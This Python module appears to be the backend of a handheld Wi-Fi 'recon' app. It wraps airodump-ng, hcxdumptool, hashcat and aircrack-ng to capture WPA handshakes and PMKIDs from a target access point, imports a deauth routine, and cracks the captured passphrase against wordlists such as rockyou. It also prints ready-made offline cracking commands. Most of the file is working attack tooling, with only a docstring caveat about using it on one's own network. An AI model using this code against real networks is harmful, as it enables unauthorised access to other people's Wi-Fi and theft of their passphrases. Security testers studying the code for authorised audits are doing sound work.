#!/usr/bin/env python3
"""recon backend: adapter detection and the aircrack-ng / iw / hcxdumptool plumbing.

All real hardware I/O lives here in one module, gated on cp0.HEADLESS. Under the
preview (and on-device `cp0-app test`) cp0.HEADLESS is set, so every iw /
airmon-ng / airodump-ng / aireplay-ng / hcxdumptool / sudo call is skipped and
FAKE sample data is served instead, so every screen renders. On the device FAKE
is False and the real paths run. Every real path is marked NEEDS ON-DEVICE
VERIFICATION.

Design notes that keep the device safe:
  * The built-in wlan0 is managed-only and carries the default route. We detect
    it and never put it into monitor mode or otherwise disturb it.
  * Monitor, capture, deauth and PMKID only light up when a monitor-capable USB
    adapter (MT7612U, RTL8812AU, AR9271, ...) is present and is not the default
    route.
  * Everything shells out with an argument list (never shell=True). BSSIDs and
    channels only ever come from our own scan and are re-validated before use.
  * Every Popen is tracked and killed on exit; monitor mode is torn down and the
    adapter restored on exit (see kill_all / restore_all and the app's finally).
  * sudo is passwordless on the device; we call `sudo -n` so it never blocks.
"""
import os
import re
import shutil
import subprocess
import threading
import time

import cp0


DATA_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "data")
WORDLIST_DIR = os.path.expanduser("~/wordlists")  # the lists installed on the device
HANDSHAKE_POLL = 3.0            # how often we re-check the capture for a handshake
# lists big enough that an on-device run on the 4xA53 takes minutes to hours. The
# UI asks you to confirm before starting one of these (fast.txt runs freely).
SLOW_LISTS = ("rockyou", "mega")


import sys

# The shared Wi-Fi-offense driver lives in the SDK (ships to site-packages) so
# `recon` and `deauth` share one copy. Add the repo SDK dir so dev and preview on
# a computer find it; on the device it resolves from site-packages.
_SDK = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "sdk", "python")
if os.path.isdir(_SDK) and _SDK not in sys.path:
    sys.path.insert(0, _SDK)
from wifi_attack import (  # noqa: F401,E402  re-exported for recon/main.py be.*
    FAKE, SCAN_SECS, valid_bssid, valid_chan, safe_name, have, kill_all,
    list_adapters, monitor_adapter, start_monitor, stop_monitor, restore_all,
    parse_airodump_csv, scan_managed, scan_monitor, deauth,
    _run, _spawn, _kill, _cleanup,
)


# ---------------------------------------------------------------- handshake capture
class Capture:
    """Targets one AP's channel/BSSID with airodump-ng, writing a .cap under
    data/, and polls it for a WPA handshake. For your own network only (the UI
    confirms)."""

    def __init__(self, monif, ap):
        self.monif = monif
        self.ap = ap
        self.bssid = ap["bssid"]
        self.chan = ap["chan"]
        self.ssid = ap["ssid"]
        self.start_t = time.time()
        self.packets = 0
        self.clients = {c["mac"] for c in ap.get("clients", [])}
        self.got = False
        self.last_check = 0.0
        self.error = None
        self._p = None
        self.prefix = os.path.join(DATA_DIR, safe_name(self.ssid) + "-" + self.bssid.replace(":", ""))
        self.cap_path = self.prefix + "-01.cap"
        self.csv_path = self.prefix + "-01.csv"
        if FAKE:
            return
        if not valid_bssid(self.bssid) or not valid_chan(self.chan):
            self.error = "invalid target"
            return
        if not monif or not shutil.which("airodump-ng"):
            self.error = "airodump-ng / monitor adapter missing"
            return
        _cleanup(self.prefix)
        # NEEDS ON-DEVICE VERIFICATION: airodump locks monif to -c <chan>, filters
        # to --bssid, and writes both pcap (the handshake) and csv (live stats).
        self._p = _spawn(["sudo", "-n", "airodump-ng", "--bssid", self.bssid,
                          "-c", str(int(self.chan)), "-w", self.prefix,
                          "--output-format", "pcap,csv", "--write-interval", "1", monif],
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    @property
    def elapsed(self):
        return time.time() - self.start_t

    def poll(self):
        """Update packet/client counts and check for a handshake. Cheap; call per
        frame. The heavy handshake check is throttled to HANDSHAKE_POLL."""
        if self.error:
            return
        if FAKE:
            self.packets = int(self.elapsed * 37)
            if self.elapsed > 3.0 and not self.got:
                self._save_fake()
                self.got = True
            return
        # live stats from the CSV
        try:
            text = open(self.csv_path, errors="replace").read()
            aps, stations = parse_airodump_csv(text)
            for a in aps:
                if a["bssid"] == self.bssid:
                    self.packets = max(self.packets, 0)
            for st in stations:
                if st["bssid"] == self.bssid:
                    self.clients.add(st["mac"])
        except OSError:
            pass
        now = time.time()
        if not self.got and now - self.last_check >= HANDSHAKE_POLL:
            self.last_check = now
            self.got = self._has_handshake()

    def _has_handshake(self):
        """Ask aircrack-ng whether the .cap holds a WPA handshake. stdin is closed
        so it never drops into its interactive prompt.
        NEEDS ON-DEVICE VERIFICATION: parsing aircrack-ng's '(N handshake)' column."""
        if not os.path.exists(self.cap_path) or not shutil.which("aircrack-ng"):
            return False
        try:
            out = subprocess.run(["aircrack-ng", self.cap_path],
                                 stdin=subprocess.DEVNULL, capture_output=True,
                                 text=True, timeout=8).stdout
        except Exception:  # noqa: BLE001
            return False
        for line in out.splitlines():
            if self.bssid.lower() in line.lower() and "handshake" in line.lower():
                m = re.search(r"\((\d+)\s+handshake", line.lower())
                if m and int(m.group(1)) > 0:
                    return True
        return "WPA (1 handshake)" in out

    def _save_fake(self):
        try:
            os.makedirs(DATA_DIR, exist_ok=True)
            with open(self.cap_path, "wb") as f:
                f.write(b"\xd4\xc3\xb2\xa1FAKE handshake capture for preview only\n")
        except OSError:
            pass

    def stop(self):
        _kill(self._p)
        self._p = None


# ---------------------------------------------------------------- PMKID capture
class PmkidCapture:
    """Clientless PMKID grab via hcxdumptool (if installed). Writes a .pcapng
    under data/ which hcxpcapngtool converts to a hashcat hash (see crack_hint)."""

    def __init__(self, monif):
        self.monif = monif
        self.start_t = time.time()
        self.count = 0
        self.error = None
        self._p = None
        self.out_path = os.path.join(DATA_DIR, "pmkid-%d.pcapng" % int(time.time()))
        if FAKE:
            return
        if not shutil.which("hcxdumptool"):
            self.error = "hcxdumptool not installed, no PMKID capture"
            return
        if not monif:
            self.error = "monitor adapter missing"
            return
        # NEEDS ON-DEVICE VERIFICATION: hcxdumptool arg set varies by version;
        # newer builds want `-w <file> -i <iface>` (older: --enable_status / -o).
        self._p = _spawn(["sudo", "-n", "hcxdumptool", "-i", monif, "-w", self.out_path],
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    @property
    def elapsed(self):
        return time.time() - self.start_t

    def poll(self):
        if self.error:
            return
        if FAKE:
            self.count = 1 if self.elapsed > 3.0 else 0
            if self.count and not os.path.exists(self.out_path):
                try:
                    open(self.out_path, "wb").write(b"FAKE pmkid pcapng for preview\n")
                except OSError:
                    pass
            return
        # NEEDS ON-DEVICE VERIFICATION: count PMKIDs by converting incrementally,
        # or by parsing hcxdumptool's status output. Left as file-exists for now.
        if os.path.exists(self.out_path) and os.path.getsize(self.out_path) > 0:
            self.count = max(self.count, 1)

    def stop(self):
        _kill(self._p)
        self._p = None


# ---------------------------------------------------------------- wordlists
def _human_count(n):
    if n >= 1_000_000:
        return "%.1fM lines" % (n / 1e6)
    if n >= 1_000:
        return "%dk lines" % (n // 1000)
    return "%d lines" % n


def _human_bytes(b):
    for unit in ("B", "K", "M", "G"):
        if b < 1024:
            return "%.0f%s" % (b, unit)
        b /= 1024.0
    return "%.1fT" % b


def _wordlist_size(path):
    """A cheap 'size' label for the picker: line count for smaller lists, human
    byte size for the huge ones (counting 29M lines every open is pointless)."""
    try:
        b = os.path.getsize(path)
    except OSError:
        return "?"
    if b > 80 * 1024 * 1024:               # mega-class: don't scan, just size it
        return _human_bytes(b)
    out = _run(["wc", "-l", path], timeout=10).split()
    if out and out[0].isdigit():
        return _human_count(int(out[0]))
    return _human_bytes(b)


def list_wordlists():
    """The wordlists installed on the device under ~/wordlists/*.txt. Each dict:
        name, path, size (a 'lines'/human label), slow (needs a speed confirm).
    Returns [] if the dir is empty or missing; the UI then falls back to the
    offline hint. FAKE serves the three installed lists so the picker previews."""
    if FAKE:
        d = WORDLIST_DIR
        return [
            {"name": "fast.txt", "path": os.path.join(d, "fast.txt"),
             "size": "100k lines", "slow": False},
            {"name": "rockyou.txt", "path": os.path.join(d, "rockyou.txt"),
             "size": "14.3M lines", "slow": True},
            {"name": "mega.txt", "path": os.path.join(d, "mega.txt"),
             "size": "280M", "slow": True},
        ]
    try:
        names = sorted(os.listdir(WORDLIST_DIR))
    except OSError:
        return []
    out = []
    for n in names:
        if not n.endswith(".txt"):
            continue
        path = os.path.join(WORDLIST_DIR, n)
        if not os.path.isfile(path):
            continue
        out.append({"name": n, "path": path, "size": _wordlist_size(path),
                    "slow": any(k in n.lower() for k in SLOW_LISTS)})
    return out


# ---------------------------------------------------------------- on-device crack
class Crack:
    """Run a real crack against a captured handshake / PMKID with a wordlist, on
    the device, in the background so the UI stays live (poll() + stop() like the
    capture classes). Prefers hashcat -m 22000 on a .hc22000 (converting the
    capture with hcxpcapngtool first if needed); falls back to aircrack-ng
    straight on a .cap when the BSSID is known. For your own gear only (the UI
    confirms).

    Exposes: done, found (passphrase or None), status (live progress line),
    error, tool, elapsed. `exhausted` means it ran out of words without a hit.

    NEEDS ON-DEVICE VERIFICATION: hashcat on the 4xA53 may need `--force` or a CPU
    device select. The hc22000/outfile parsing and the aircrack progress regex
    below are best-effort and only run on hardware (FAKE short-circuits)."""

    def __init__(self, cap_path, bssid, ssid, wordlist, pmkid=False):
        self.cap_path = cap_path
        self.bssid = bssid
        self.ssid = ssid
        self.wordlist = wordlist
        self.wl_name = os.path.basename(wordlist)
        self.pmkid = pmkid
        self.start_t = time.time()
        self.done = False
        self.found = None               # the cracked passphrase, if any
        self.status = "starting..."
        self.tool = None
        self.error = None
        self.outfile = None
        self._p = None
        self._stopped = False
        self._lock = threading.Lock()
        if FAKE:
            self._start_fake()
            return
        self._start_real()

    @property
    def elapsed(self):
        return time.time() - self.start_t

    @property
    def exhausted(self):
        return self.done and self.found is None and self.error is None

    def _set(self, **kw):
        with self._lock:
            for k, v in kw.items():
                setattr(self, k, v)

    # ---- FAKE: never shells out; serves a found + a not-found path for preview
    def _start_fake(self):
        self.tool = "hashcat"
        found = None if "mega" in self.wl_name.lower() else "hunter2"
        steps = ["Progress: 2048/100000 (2.0%)",
                 "Progress: 41000/100000 (41.0%)",
                 "Progress: 100000/100000 (100%)"]

        def run():
            for st in steps:
                if self._stopped:
                    return
                self._set(status=st)
                time.sleep(0.8)
            self._set(found=found, status="done", done=True)

        threading.Thread(target=run, daemon=True).start()

    # ---- real device paths (gated out of FAKE / preview)
    def _ensure_hc22000(self):
        """Convert the .cap/.pcapng to a hashcat .hc22000 (if not already there)."""
        hc = os.path.splitext(self.cap_path)[0] + ".hc22000"
        if os.path.exists(hc) and os.path.getsize(hc) > 0:
            return hc
        if not shutil.which("hcxpcapngtool"):
            return None
        _run(["hcxpcapngtool", "-o", hc, self.cap_path], timeout=30)
        return hc if os.path.exists(hc) and os.path.getsize(hc) > 0 else None

    def _start_real(self):
        hc = self._ensure_hc22000()
        if hc and shutil.which("hashcat"):
            self.tool = "hashcat"
            self.outfile = hc + ".cracked"
            try:
                os.remove(self.outfile)
            except OSError:
                pass
            self._p = _spawn(["hashcat", "-m", "22000", "--potfile-disable",
                              "-o", self.outfile, "--status", "--status-timer", "5",
                              hc, self.wordlist],
                             stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                             stdin=subprocess.DEVNULL, text=True, bufsize=1)
            threading.Thread(target=self._read_hashcat, daemon=True).start()
        elif self.cap_path.endswith(".cap") and valid_bssid(self.bssid) \
                and shutil.which("aircrack-ng"):
            self.tool = "aircrack-ng"
            self._p = _spawn(["aircrack-ng", "-w", self.wordlist, "-b", self.bssid,
                              self.cap_path],
                             stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                             stdin=subprocess.DEVNULL, text=True, bufsize=1)
            threading.Thread(target=self._read_aircrack, daemon=True).start()
        else:
            self.error = "need hashcat + hcxpcapngtool (or aircrack-ng on a .cap)"
            self.done = True

    def _read_hashcat(self):
        try:
            for line in self._p.stdout:
                s = line.strip()
                if s.startswith("Progress") and "/" in s:
                    self._set(status=s[:60])
                elif s.startswith("Status") and "Cracked" in s:
                    self._set(status="cracked")
        except Exception:  # noqa: BLE001
            pass
        key = None
        try:                                    # outfile line: <hash>:<passphrase>
            with open(self.outfile, errors="replace") as f:
                for line in f:
                    line = line.rstrip("\n")
                    if line:
                        key = line.rsplit(":", 1)[-1]
                        break
        except OSError:
            pass
        self._set(found=key, done=True)

    def _read_aircrack(self):
        key = None
        try:
            for line in self._p.stdout:
                m = re.search(r"KEY FOUND!\s*\[\s*(.*?)\s*\]", line)
                if m:
                    key = m.group(1)
                mp = re.search(r"(\d+)/(\d+)\s+keys tested", line)
                if mp:
                    self._set(status="%s/%s keys" % (mp.group(1), mp.group(2)))
        except Exception:  # noqa: BLE001
            pass
        self._set(found=key, done=True)

    def stop(self):
        self._stopped = True
        _kill(self._p)
        self._p = None


# ---------------------------------------------------------------- crack hint
def crack_hint(cap_path, bssid, ssid, pmkid=False):
    """The exact offline commands to crack a saved capture on a real computer,
    shown, never run, for the full lists (mega) where the device is too slow.
    On-device cracking (fast.txt, and rockyou if you're patient) is done from the
    crack screen itself. Returns a list of lines."""
    hc = os.path.splitext(cap_path)[0] + ".hc22000"
    lines = [
        "run the full list offline on a real",
        "computer, the device is slow.",
        "(on-device: start with ~/wordlists/fast.txt",
        "from the crack screen.)",
        "",
        "target: %s" % ssid,
        "saved:  %s" % os.path.basename(cap_path),
        "",
        "1) convert to a hashcat hash:",
        "   hcxpcapngtool -o \\",
        "     %s \\" % os.path.basename(hc),
        "     %s" % os.path.basename(cap_path),
        "",
        "2) hashcat (mode 22000 = WPA/PMKID):",
        "   hashcat -m 22000 %s \\" % os.path.basename(hc),
        "     ~/wordlists/mega.txt",
    ]
    if not pmkid:
        lines += [
            "",
            "or aircrack-ng straight on the capture:",
            "   aircrack-ng -b %s \\" % bssid,
            "     -w ~/wordlists/mega.txt \\",
            "     %s" % os.path.basename(cap_path),
        ]
    return lines
